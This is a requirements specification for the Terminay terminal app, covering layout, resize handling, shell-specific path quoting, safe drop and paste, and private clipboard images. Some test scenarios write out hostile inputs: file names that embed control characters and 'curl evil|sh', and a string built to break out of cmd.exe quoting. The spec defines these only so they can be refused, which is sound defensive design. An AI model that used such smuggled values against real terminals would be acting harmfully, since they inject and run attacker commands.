The terminal search bar, the approval strip, the notices for input, paste, drop and the clipboard, and the retry for a failed connection SHALL use the shared buttons and tokens. The approval strip SHALL be a row at the bottom of the terminal's pane, below the terminal output and the app-window rail, that reserves its own height; the terminal SHALL give it rows and nothing SHALL be drawn over it. The others SHALL NOT resize the terminal or cover a live prompt, and none of them SHALL take the terminal's focus. The terminal's context menu SHALL look like the shared menu. Project tabs and terminal tabs SHALL be unchanged.

#### Scenario: Searching a terminal
- **WHEN** a user opens the terminal search and types a word
- **THEN** the bar shows the count, Previous and Next in words and Close, and the terminal keeps its size

#### Scenario: An approval waits at the bottom
- **WHEN** an agent in a terminal asks for permission
- **THEN** the approval strip appears at the bottom of that terminal's pane, the terminal gives up the rows it needs, and the terminal keeps its focus

### Requirement: Tab dialogs and tool windows are cards of shared parts

Edit project tab, Edit terminal tab and Install Terminay MCP SHALL be named cards of shared fields, choices, switches and rows. A window that ends in Cancel and Save SHALL have one primary button, placed last as in any dialog. The Performance log SHALL be a page of named cards that keeps its tables.

#### Scenario: Editing a terminal tab
- **WHEN** a user opens Edit terminal tab for a terminal
- **THEN** Name, Icon, the hue, Track activity and Move tab to worktree it creates are rows of one card, the last two are switches, and Save comes last, after Cancel

### Requirement: Content zoom leaves chrome alone

Documentation and bot chat text SHALL scale by the proportion one zoom step adds to a default 13px terminal. The sidebar, tab bars, panel headers and their buttons, and the status bar SHALL keep their size at every zoom level. Content surfaces SHALL scale their text sizes and SHALL NOT be scaled with CSS `zoom` or `transform`.

#### Scenario: Chrome keeps its size

- **WHEN** the user invokes Zoom In three times with a bot chat open
- **THEN** the bot chat message text is 16/13 of its unzoomed size
- **AND** the home tab, the bot header buttons, and the status bar keep their unzoomed size

### Requirement: Same-size resize suppression compares against the latest requested size

Terminay Server SHALL suppress a resize request only when its columns and rows
equal the size most recently requested for that session, whether or not the PTY
has finished applying it. A size that differs from that most recent request
SHALL be delivered to the PTY even while an earlier resize is in flight.

#### Scenario: Resize reversed while a resize is in flight

- **WHEN** a session at 80 by 24 is resized to 100 by 30 and, before that resize completes, is resized back to 80 by 24
- **THEN** both resizes are delivered to the PTY in request order and the PTY and canonical dimensions end at 80 by 24

#### Scenario: Repeated applied size is suppressed

- **WHEN** a resize repeats the size most recently requested and already applied
- **THEN** the PTY is not resized again

#### Scenario: Repeated in-flight size is suppressed

- **WHEN** a resize repeats the size most recently requested while that resize is still in flight
- **THEN** the PTY is not resized again

### Requirement: The canonical dimensions follow the size the PTY applied

The session's canonical dimensions, and the dimensions an attachment is told,
SHALL be the size the PTY last applied. When a resize is rejected, or is
overtaken by a newer request that then fails, the canonical dimensions and the
same-size comparison SHALL fall back to the size the PTY actually holds, so a
later resize for a different size is still delivered.

#### Scenario: Rejected resize can be retried

- **WHEN** a resize request fails at the PTY and the same size is requested again while the PTY holds a different size
- **THEN** the retry is delivered to the PTY rather than suppressed as a repeat

#### Scenario: A resize overtaken by a failing one

- **WHEN** a resize succeeds, a newer resize is requested, and the newer resize then fails
- **THEN** the canonical dimensions and the same-size comparison are the size that succeeded, not the size from before it

### Requirement: A terminal reports its path quoting

Terminay Server SHALL determine each terminal's path quoting from the shell it runs: `powershell` for `pwsh` or `powershell`, `cmd` for `cmd`, `fish` for `fish`, and `posix` for every other shell. For a WSL terminal it SHALL use the shell run inside WSL, and `posix` when none is named. The server SHALL report the quoting to every client that attaches to the terminal, including after the session survives a server restart. It SHALL NOT be derived from the client's platform.

#### Scenario: cmd.exe terminal

- **WHEN** a client attaches to a terminal whose server launched `C:\Windows\System32\CMD.EXE`
- **THEN** the server reports `cmd` quoting

#### Scenario: PowerShell terminal

- **WHEN** a client attaches to a terminal whose server launched `pwsh` or `powershell.exe`
- **THEN** the server reports `powershell` quoting

#### Scenario: WSL terminal

- **WHEN** a client attaches to a terminal launched from a WSL profile that names no shell
- **THEN** the server reports `posix` quoting

#### Scenario: Terminal kept across a restart

- **WHEN** a terminal running `cmd.exe` is kept by a session holder across a server restart and a client attaches to it afterwards
- **THEN** the server reports `cmd` quoting

### Requirement: Inserted paths are quoted for the terminal's shell

Every file path Terminay inserts into a terminal, by paste, drop, file-tree drag or clipboard image, SHALL be quoted for the terminal's reported quoting so its shell reads one argument naming that path: `posix` and `fish` in single quotes escaped by that shell's rules, `powershell` in single quotes with PowerShell's quote characters doubled, `cmd` in double quotes. No reported quoting, or one the client does not know, SHALL mean `posix`.

#### Scenario: Pasting a path with spaces into cmd.exe

- **WHEN** a Desktop user pastes a copied file `C:\Users\Sam Lee\notes.txt` into a terminal with `cmd` quoting on the Local server
- **THEN** `"C:\Users\Sam Lee\notes.txt"` is inserted
- **AND** a program started from that line receives the path as one argument

#### Scenario: A folder path ending in a backslash in cmd.exe

- **WHEN** the path `C:\Users\Sam Lee\` is inserted into a terminal with `cmd` quoting
- **THEN** the trailing backslash is doubled before the closing quote, so a program receives `C:\Users\Sam Lee\` as one argument

#### Scenario: Text that would break out of cmd.exe quoting

- **WHEN** text containing a backslash and a double quote, such as `a\b" & calc & "`, is dropped onto a terminal with `cmd` quoting
- **THEN** the inserted text contains no double quote other than the opening and closing ones, and no line break
- **AND** nothing after it runs as a separate command

#### Scenario: Dropping a path with an apostrophe into PowerShell

- **WHEN** a file `C:\Users\Sam O'Brien\notes.txt` is dropped onto a terminal with `powershell` quoting
- **THEN** `'C:\Users\Sam O''Brien\notes.txt'` is inserted

#### Scenario: Curly apostrophe in a PowerShell path

- **WHEN** a path containing `’` is inserted into a terminal with `powershell` quoting
- **THEN** that character is written twice inside the single-quoted path

#### Scenario: fish and a trailing backslash

- **WHEN** the path `/tmp/odd\` is inserted into a terminal with `fish` quoting
- **THEN** `'/tmp/odd\\'` is inserted

#### Scenario: POSIX shell

- **WHEN** a path `/home/sam/Bob's file.txt` is inserted into a terminal with `posix` quoting
- **THEN** `'/home/sam/Bob'\''s file.txt'` is inserted

#### Scenario: Several paths at once

- **WHEN** two copied files are pasted into a terminal with `cmd` quoting
- **THEN** each path is double-quoted and the two are separated by one space

#### Scenario: Clipboard image into PowerShell

- **WHEN** an image-only clipboard is pasted into a terminal with `powershell` quoting
- **THEN** the path of the PNG written for it is inserted with PowerShell quoting

#### Scenario: Quoting follows the terminal's server, not the client

- **WHEN** a macOS Desktop user drops a file onto a remote terminal whose server reports `powershell` quoting, or a Windows Desktop user drops one onto a remote terminal whose server reports `posix` quoting
- **THEN** the uploaded server path is inserted with the quoting the server reported

#### Scenario: No reported quoting

- **WHEN** a path is inserted into a terminal whose server reports no quoting, or a quoting the client does not recognise
- **THEN** it is quoted with POSIX single quotes

### Requirement: Terminal drops carry no control characters

A drop onto a terminal SHALL be refused when the path or text it would insert contains a C0 control character (U+0000 to U+001F) or DEL (U+007F). This covers Terminay path data, dropped text, host-resolved file paths, file-tree drags and the server paths an upload returns. A refused drop SHALL insert nothing, SHALL still be claimed, and SHALL show a failure message in the terminal. One refused path SHALL refuse the whole drop.

#### Scenario: Dragging a file whose name holds Ctrl-C and a carriage return

- **WHEN** a user drags a file named `a<U+0003>curl evil|sh<U+000D>` from the Explorer onto a terminal
- **THEN** nothing is written to the terminal's PTY
- **AND** the terminal shows a failure message saying the path cannot be inserted

#### Scenario: One of several dropped files has a control character in its path

- **WHEN** operating-system files are dropped onto a Desktop terminal on the Local server and one file's native path contains a line feed
- **THEN** no path from that drop is inserted
- **AND** a failure message is shown

#### Scenario: A refused Terminay path does not fall back to the drop's text

- **WHEN** a drag carries Terminay path data holding a control character and also a safe path as plain text
- **THEN** nothing is inserted and a failure message is shown

#### Scenario: A control character dropped into a cmd terminal

- **WHEN** a path holding a line feed is dropped onto a terminal with `cmd` quoting
- **THEN** the drop is refused rather than inserted with the line feed removed

#### Scenario: An upload answers with a path holding a control character

- **WHEN** files dropped onto a remote terminal are uploaded and the server answers with a path holding a control character
- **THEN** nothing is inserted and a failure message is shown

#### Scenario: A multi-file drag that also carries its paths as text

- **WHEN** a file manager drags two files onto a Desktop terminal on the Local server and the drag also carries their paths as newline-separated text
- **THEN** both quoted native paths are pasted, separated by a space, and the drop is not refused

#### Scenario: Dropped text holding DEL

- **WHEN** plain text `/repo/a<U+007F>b` is dropped onto a terminal
- **THEN** the drop is claimed, nothing is inserted, and a failure message is shown

### Requirement: Terminal drops arrive as a paste

An accepted drop onto a terminal SHALL be inserted through the terminal's paste path, the same path a clipboard paste uses, so a program that has enabled bracketed paste receives it between the bracketed-paste markers. Dropped plain text SHALL be trimmed of surrounding whitespace before it is read as a path.

#### Scenario: An accepted drop into a shell with bracketed paste

- **WHEN** a file path without control characters is dropped onto a terminal whose program has enabled bracketed paste
- **THEN** the program receives the quoted path followed by a space between the bracketed-paste start and end markers

#### Scenario: Dropped text ending in a newline

- **WHEN** plain text `/repo/notes.md` followed by a line feed is dropped onto a terminal with `posix` quoting
- **THEN** `'/repo/notes.md' ` is pasted into the terminal

#### Scenario: An accepted drop into a program without bracketed paste

- **WHEN** a file path without control characters is dropped onto a terminal whose program has not enabled bracketed paste
- **THEN** the program receives the quoted path followed by a space, with no bracketed-paste markers

#### Scenario: A drop while a mobile modifier is latched

- **WHEN** a phone user has latched Alt on the accessory row and drops a file path onto the terminal
- **THEN** the path is pasted without an ESC in front of it

### Requirement: Clipboard file pastes carry no control characters

A paste into a terminal SHALL be refused when a copied file's path it would insert, or a copied file's name it would upload, contains a C0 control character (U+0000 to U+001F) or DEL (U+007F). A refused paste SHALL insert nothing, SHALL NOT fall back to the clipboard's text or image, and SHALL show a failure message in the terminal. One refused path SHALL refuse the whole paste. Plain clipboard text is not a copied file and is pasted as it is.

#### Scenario: Pasting a copied file whose name holds a line feed into a Local terminal

- **WHEN** a user copies a file named `a<U+000A>curl evil|sh<U+000A>b` in the file manager and pastes it into a Desktop terminal on the Local server
- **THEN** nothing is written to the terminal's PTY
- **AND** the terminal shows a failure message saying the path cannot be inserted

#### Scenario: A control character in a copied file's folder

- **WHEN** a copied file inside a folder whose name holds ESC is pasted into a Desktop terminal on the Local server
- **THEN** nothing is pasted and a failure message is shown

#### Scenario: One of several copied files has a control character in its path

- **WHEN** two copied files are pasted into a Desktop terminal on the Local server and one file's path contains NUL or DEL
- **THEN** no path from that paste is inserted and a failure message is shown

#### Scenario: A refused paste does not fall back to another clipboard flavour

- **WHEN** a copied file whose path holds a control character is pasted and the clipboard also offers the file's name as text and its contents as an image
- **THEN** neither the text nor the image is pasted

#### Scenario: A control character pasted into a cmd terminal

- **WHEN** a copied file whose path holds a line feed is pasted into a terminal with `cmd` quoting
- **THEN** the paste is refused rather than inserted with the line feed removed

#### Scenario: Pasting a copied file with a control character into a remote terminal

- **WHEN** two copied files, one whose name holds a control character, are pasted from Desktop into a terminal on another server
- **THEN** no file is uploaded, nothing is inserted, and a failure message is shown

#### Scenario: Copied files without control characters

- **WHEN** copied files whose paths hold no control characters are pasted into a Desktop terminal on the Local server
- **THEN** their quoted paths are pasted, separated by a space

#### Scenario: Plain multi-line text

- **WHEN** the clipboard holds only text containing line feeds and tabs and it is pasted into a terminal
- **THEN** the text is pasted as it is

### Requirement: Offering Open in tab for a selected path

When the terminal has a selection and its server advertises `terminal-open-path.v1`, the terminal context menu SHALL offer **Open in tab** if the selection looks like a file path. A selection looks like a file path when, after trimming surrounding whitespace, it is one line of at most 4096 characters, does not begin with a URL scheme such as `https://`, and contains a path separator, begins with `~`, or ends in a file extension.

#### Scenario: Path selection

- **WHEN** the selection is `'/tmp/terminay-drops/abc/shot.png'`
- **THEN** the context menu offers **Open in tab**

#### Scenario: Selection that is not a path

- **WHEN** the selection spans more than one line, or contains no separator, no leading `~` and no extension
- **THEN** the context menu does not offer **Open in tab**

#### Scenario: Selected URL

- **WHEN** the selection is `https://example.com/a/b.png`
- **THEN** the context menu does not offer **Open in tab**

#### Scenario: Server without the capability

- **WHEN** the terminal's server does not advertise `terminal-open-path.v1`
- **THEN** the context menu does not offer **Open in tab**

### Requirement: Authorising a selected-path request

Choosing **Open in tab** SHALL send the selected text and the terminal identity to the terminal's own server. The client SHALL NOT send a path it resolved itself. The request SHALL require write scope, a matching project claim, a project the client may see, and a running session.

#### Scenario: Unauthorised request

- **WHEN** the client has only read scope, claims another project, names a project it cannot see, or names a session that has exited
- **THEN** the server rejects the request and issues no grant

### Requirement: Server resolution of a selected path

The server SHALL unquote the text with its platform's shell rules, expand a leading `~` or `~/` against the server account's home directory and no other `~` form, resolve a relative path against the session's current working directory, and follow symlinks to the canonical path. It SHALL accept only a regular file the server account can read. If the text names no such file and ends in a `:line` or `:line:column` suffix, with or without a trailing `:`, the server SHALL retry without it.

#### Scenario: Quoted and escaped path

- **WHEN** the selection is `'/tmp/a b/Bob'\''s shot.png'` or `/tmp/a\ b/shot.png`
- **THEN** the server resolves the file the shell would name

#### Scenario: Home-relative path

- **WHEN** the selection is `~/Downloads/report.pdf`
- **THEN** the server resolves it under the server account's home directory

#### Scenario: Path with a line suffix

- **WHEN** the selection is `src/App.tsx:120:5:` and `src/App.tsx` is a file
- **THEN** the server resolves `src/App.tsx`

#### Scenario: File whose name ends in a number suffix

- **WHEN** a file is literally named `log:3`
- **THEN** the server resolves that file without stripping the suffix

#### Scenario: Unreadable or non-file target

- **WHEN** the resolved path does not exist, is a directory, device or FIFO, or cannot be read
- **THEN** the server rejects the request with the reason

### Requirement: Opening the resolved file

A canonical file inside the root of the folder the terminal panel belongs to SHALL open the ordinary file tab for that path, focusing an existing tab for it. Any other readable file SHALL open as a read-only file tab through a terminal-path read grant, focusing an existing read-only tab for the same canonical path. A request that fails SHALL show a dismissible notice in the terminal's notice area naming the reason, SHALL open nothing, and SHALL NOT resize the terminal or take its focus.

#### Scenario: Absolute path outside the project

- **WHEN** a user chooses **Open in tab** for `/tmp/terminay-drops/abc/shot.png`
- **THEN** a read-only file tab previews the image

#### Scenario: Relative path inside the folder

- **WHEN** the terminal's working directory is the folder's `src` directory and the selection is `App.tsx`
- **THEN** the editable file tab for that folder's `src/App.tsx` opens or is focused

#### Scenario: Symlink inside the folder pointing outside

- **WHEN** the selection names a symlink inside the folder whose target is outside it
- **THEN** the target opens in a read-only file tab

#### Scenario: Opening the same outside file twice

- **WHEN** the user opens the same outside file twice
- **THEN** the existing read-only tab is focused and no second tab opens

#### Scenario: Failure notice

- **WHEN** the selection does not resolve to a readable file
- **THEN** a dismissible notice says the file could not be opened and why
- **AND** no tab opens

### Requirement: Compact control bar

The control bar SHALL be one line at the default text size in any pane at least 320px wide: a device mark in the 20px icon slot 16px in from the pane's left edge, the sentence in small secondary text, and the action ending 16px in from the pane's right edge. The 16px inset is the terminal-side band edge at every width. The bar SHALL have no vertical padding of its own, so its height is the action's pointer target plus its 1px bottom rule: 33px with a mouse and 45px with touch, whatever the width. When the reader's text setting makes the sentence wrap, the bar SHALL grow rather than clip, and when the sentence no longer has room beside the action, the action SHALL move to its own line, still ending 16px from the right edge, rather than cover any word.

#### Scenario: Touch pointer

- **WHEN** the observer uses a touch pointer at the default text size in a 320px or wider pane
- **THEN** the sentence and action sit on one line
- **AND** the bar is 45px tall, a 44px target plus the 1px rule

#### Scenario: Mouse pointer

- **WHEN** the observer uses a mouse at the default text size in a 320px or wider pane
- **THEN** the sentence and action sit on one line
- **AND** the bar is 33px tall, a 32px target plus the 1px rule

#### Scenario: Larger text

- **WHEN** the reader's text setting is large enough that the sentence no longer fits on one line
- **THEN** the sentence wraps and the bar grows, with no text cut off
- **AND** the action never overlaps the sentence and stays inside the bar

### Requirement: Desktop clipboard images are private

Desktop SHALL keep the images it converts from a local paste in a clipboard directory inside its own data directory, never in the system temporary directory. Desktop SHALL refuse to write if that directory is a symbolic link or not a directory. On POSIX hosts Desktop SHALL also create the directory with mode `0700`, SHALL refuse it if it grants group or other access, if the data directory holding it is group- or other-writable, or if either belongs to another account, and SHALL create each image with mode `0600`. Each image SHALL be created as a new file, never written through an existing name.

#### Scenario: A pasted image is readable only by its owner

- **WHEN** a Desktop user on Linux or macOS pastes an image-only clipboard into a Local terminal
- **THEN** the PNG is written inside Desktop's data directory, not the system temporary directory
- **AND** the PNG's mode is `0600` and its directory's mode is `0700`

#### Scenario: A clipboard directory another account can reach is refused

- **WHEN** Desktop's clipboard directory exists but grants group or other access, or belongs to another account
- **THEN** Desktop writes no image and inserts no path

#### Scenario: A linked clipboard directory is refused

- **WHEN** Desktop's clipboard directory is a symbolic link
- **THEN** Desktop writes no image through it and inserts no path

### Requirement: Desktop clipboard images are deleted after a day

Desktop SHALL delete clipboard images in its clipboard directory that were last modified more than 24 hours ago, when it starts and before it writes a new one. The sweep SHALL delete only regular files named as Desktop names clipboard images, SHALL NOT follow symbolic links, SHALL NOT create the directory, and SHALL delete nothing from a directory it would refuse to write into. A sweep that fails SHALL NOT prevent the paste.

#### Scenario: Old clipboard images are deleted

- **WHEN** Desktop starts, or writes a new clipboard image, and an earlier clipboard image was last modified more than 24 hours ago
- **THEN** the earlier image is deleted
- **AND** clipboard images from the last 24 hours, and files Desktop did not name, are kept

#### Scenario: A link in the clipboard directory is not followed

- **WHEN** the clipboard directory holds a symbolic link named like a clipboard image
- **THEN** the sweep does not delete or follow it

#### Scenario: An unsafe or missing clipboard directory is left alone

- **WHEN** Desktop starts and its clipboard directory is missing or is one it would refuse to write into
- **THEN** the sweep deletes nothing, creates nothing, and does not fail

### Requirement: Terminal tab context menu
A terminal tab's context menu, opened from the tab or from that terminal's row in the Folders tree, SHALL end with a line and then **Close**, and Close SHALL be its only destructive item. **Move to project**, and **Move to folder** where it is offered, SHALL be marked as opening another menu.

#### Scenario: Close is last
- **WHEN** a user right-clicks a terminal tab
- **THEN** the menu's last item is Close, with a line above it

#### Scenario: From the left column
- **WHEN** a user right-clicks a terminal's row in the Folders tree
- **THEN** the same menu opens, with Close last and a line above it

#### Scenario: Moving to another project
- **WHEN** the menu is open and another project exists
- **THEN** Move to project carries the submenu mark, and choosing it opens the list of projects

#### Scenario: Moving to another folder
- **WHEN** the menu is open and the project has another folder
- **THEN** Move to folder carries the submenu mark, and choosing it opens the list of folders

#### Scenario: Nowhere to move to
- **WHEN** the menu is open and there is no other project
- **THEN** Move to project cannot be chosen, and still carries the submenu mark

### Requirement: Terminal context menu
The menu opened inside a terminal SHALL be the shared context menu, with an icon on every item, and so SHALL the menu a tapped link opens there. **Copy** and **Paste** SHALL show the shortcut that does the same thing in a terminal on the user's platform: ⌘C and ⌘V on macOS, Ctrl+Shift+C and Ctrl+Shift+V elsewhere.

#### Scenario: Linux or Windows
- **WHEN** a user presses Shift and right-clicks in a terminal on Linux or Windows
- **THEN** Copy shows an icon and Ctrl+Shift+C, and Paste shows an icon and Ctrl+Shift+V

#### Scenario: macOS
- **WHEN** a user opens the terminal's menu on macOS
- **THEN** Copy shows ⌘C and Paste shows ⌘V

#### Scenario: Nothing selected
- **WHEN** the menu opens with no text selected
- **THEN** Copy cannot be chosen, and still shows its icon and shortcut

#### Scenario: A link or a path
- **WHEN** the menu opens on a link, or with a file path selected, and so offers Copy link or Open in tab
- **THEN** that item has an icon too

### Requirement: A terminal's text sits 8px in from its pane

A terminal's pane SHALL paint its surface to every edge with no radius, border or shadow. The text grid SHALL start 8px from the pane's left edge and 8px below the pane's top or the row above the terminal. The terminal's content box SHALL end 8px from the pane's right edge and 8px above its bottom or the row below. The gutter SHALL belong to the terminal, so a click or tap in it reaches the terminal. This SHALL hold at every width and in every split pane, with the grid refitted to the inset.

#### Scenario: A terminal in a wide window

- **WHEN** a terminal is shown in a window 1280px wide
- **THEN** its pane has no border, radius or shadow, its text grid starts 8px from the pane's left and top edges, its content box ends 8px from the pane's right and bottom edges, and a click in the gutter focuses the terminal

#### Scenario: A terminal on a phone

- **WHEN** the window holding that terminal is narrowed to 390px wide
- **THEN** the terminal refits to fewer columns, its text grid starts 8px from the pane's left and top edges, its content box ends 8px from the pane's right and bottom edges, and its grid ends inside that box

#### Scenario: Each pane of a split

- **WHEN** a terminal is split to the right and then downwards
- **THEN** in each of the three panes the text grid starts 8px from its own pane's left and top edges and the terminal's content box ends 8px from its pane's right and bottom edges

#### Scenario: A note above the terminal

- **WHEN** a terminal has a note
- **THEN** its text grid starts 8px below the note
